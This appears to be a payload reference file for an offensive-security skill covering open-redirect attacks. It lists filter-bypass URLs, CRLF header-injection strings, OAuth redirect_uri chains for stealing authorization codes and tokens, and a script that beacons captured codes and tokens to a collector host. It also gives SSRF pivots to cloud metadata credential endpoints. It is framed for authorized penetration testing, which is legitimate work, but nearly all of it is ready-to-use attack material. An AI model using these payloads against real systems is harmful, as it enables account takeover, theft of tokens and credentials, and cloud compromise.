# Open Redirect Arsenal — `godmode-open-redirect`

Exhaustive filter-bypass payloads and OAuth/OIDC token-theft chains. **Authorized testing only** — canary/collector hosts are yours, OAuth chains use test accounts you own, phishing needs explicit written authorization. `SKILL.md` carries the curated subset.

Legend: `target.example` = target; `evil.test`/`canary.your-lab.test`/`collector.your-lab.test` = hosts you control.

---

## 1. Confirmation canary

```text
?redirect=https://canary.your-lab.test        ?next=https://canary.your-lab.test
# Confirm the BROWSER navigates (302 Location or JS location change), not just reflection.
```

## 2. Protocol-relative & slash tricks (defeat "must start with /")

```text
//evil.test                 /\/evil.test               /%2f%2fevil.test
\/\/evil.test               /\evil.test                %2f%2fevil.test
/%5cevil.test               /\.evil.test               ///evil.test
https:/evil.test            https:evil.test            https:/\evil.test
```

## 3. Userinfo (`@`) abuse (host is evil.test; everything before @ is "username")

```text
https://target.example@evil.test
https://target.example%40evil.test
https://evil.test\@target.example
https://evil.test%2f@target.example
https://target.example%252f@evil.test            (double-encoded separator)
https://target.example%23@evil.test              (# before @)
https://target.example%3F@evil.test              (? before @)
```

## 4. Whitelist substring / prefix / suffix flaws

```text
contains("target.example")      -> https://target.example.evil.test   https://eviltarget.example   https://evil.test/target.example
startsWith("https://target")    -> https://target.evil.test
startsWith("https://target.example") -> https://target.example.evil.test  https://target.example@evil.test
endsWith("target.example")      -> https://eviltarget.example (no leading dot in the check: register a look-alike)
endsWith(".target.example")     -> not registrable; needs a real subdomain (takeover or a second redirect there)
```

## 5. Scheme tricks

```text
https:evil.test        (no //)             https:/evil.test
//evil.test            (protocol-relative) \/\/evil.test
javascript:alert(1)    (JS location sink -> DOM XSS; pivot to godmode-xss)
data:text/html,<script>...</script>        (some sinks)
vbscript: / file: / mailto:                (legacy/edge sinks)
```

## 6. Host-confusion control chars & IDN

```text
https://evil.test%09target.example      (tab)        https://evil.test%0d%0a.target.example  (CRLF)
https://evil.test%00.target.example     (null)       https://evil.test%20.target.example     (space)
https://evil.test#.target.example       (fragment)   https://evil.test?.target.example       (query)
https://evil.test%E3%80%82target.example  (ideographic full stop U+3002 -> normalizes to '.')
https://evil。test                        (fullwidth dot in your own host, IDN)
https://evil.test%EF%BC%8Etarget          (fullwidth full stop U+FF0E)
```

## 7. CRLF → header injection (if it reaches a `Location` header)

```text
%0d%0aLocation:%20https://evil.test
%0d%0aSet-Cookie:%20session=attacker
/redirect?url=%0d%0a%0d%0a<html>...     (response splitting; see godmode-xss / smuggling)
```

## 8. Encoding layers (against normalizing filters)

```text
single:  %2f%2fevil.test          %5cevil.test
double:  %252f%252fevil.test      %255cevil.test
unicode: %u002f%u002fevil.test    (legacy IIS)
mixed:   /%2f/evil.test           /%5c%5cevil.test
```

## 9. Per-sink payloads

```javascript
// DOM sink patterns (payload => ?returnUrl=//evil.test or https://target.example@evil.test):
location.href = param;  location = param;  location.assign(param);  location.replace(param);
window.open(param);     document.location = param;
// javascript: in any of these -> DOM XSS (higher impact).
```

```html
<!-- meta-refresh sink -->
<meta http-equiv="refresh" content="0;url=//evil.test">
```

```http
# server-side 3xx sink
GET /out?url=//evil.test HTTP/1.1
-> HTTP/1.1 302 Found
   Location: //evil.test
```

---

## 10. OAuth / OIDC redirect_uri → code/token theft → ATO

### Case A — trusted-host open redirect carries the code off-site

```text
/authorize?client_id=APP&response_type=code
          &redirect_uri=https://target.example/callback?next=//evil.test
          &scope=openid%20email&state=xyz
# target.example/callback receives the code, then its OWN open redirect forwards the victim
# (and the code, if carried in URL) to evil.test. Attacker exchanges the code -> victim account.
```

### Case B — implicit flow, token in fragment preserved by a client-side redirect

```text
/authorize?client_id=APP&response_type=token&redirect_uri=https://target.example/cb&state=xyz
# If /cb does  location = param  and the #access_token=... fragment rides along, the token lands
# on the attacker host.
```

### Case C — weak redirect_uri matching at the authorization server

```text
redirect_uri=https://target.example.evil.test/cb      (prefix/contains match)
redirect_uri=https://eviltarget.example/cb             (suffix match without a leading dot)
redirect_uri=https://target.example@evil.test/cb       (userinfo)
redirect_uri=https://target.example/cb/../../evil      (path traversal normalized wrong)
redirect_uri=https://target.example/cb/%2e%2e/evil     (encoded traversal)
redirect_uri=https://target.example/cb%2f@evil.test    (encoded separator)
redirect_uri=https://target.example/cb#@evil.test      (fragment/userinfo)
```

### Case D — returnTo / next parameter OAuth tampering (CVE-2025-67716 class)

```text
# SDKs that forward returnTo/next after login, or inject it into the authorize request, may:
#  - redirect off-site post-login:    /login?returnTo=//evil.test
#  - inject extra OAuth params:        /login?returnTo=/%3Fprompt%3Dnone%26redirect_uri%3D//evil.test
#  - smuggle CR/LF/tab (next-intl class): /login?next=/%0a//evil.test
```

### Capture scaffold (lab / your own accounts)

```html
<!-- Host on evil.test. Logs the incoming code/access_token from query OR fragment. -->
<script>
const q = new URLSearchParams(location.search);
const f = new URLSearchParams(location.hash.slice(1));
const cred = q.get('code') || f.get('access_token') || location.href;
navigator.sendBeacon('https://collector.your-lab.test/oauth', cred);
</script>
```

Prove impact by exchanging a **test** code once at the token endpoint; redact token values in the report. A stolen `access_token` alone may not equal full ATO if a session cookie is also required — report the demonstrated impact, cite exact-matching + PKCE (RFC 9700) as the fix.

## 11. SSRF pivot via server-side redirect

```text
# App only fetches https://target.example/* but FOLLOWS redirects:
https://target.example/redirect?url=http://169.254.169.254/latest/meta-data/    (cloud metadata)
https://target.example/redirect?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
https://target.example/redirect?url=http://127.0.0.1:6379/                       (internal Redis)
https://target.example/redirect?url=http://[::1]:8080/                           (IPv6 loopback)
https://target.example/redirect?url=http://metadata.google.internal/computeMetadata/v1/
```

Hand off to `godmode-ssrf`; the open redirect is the allowlist-bypass entry.
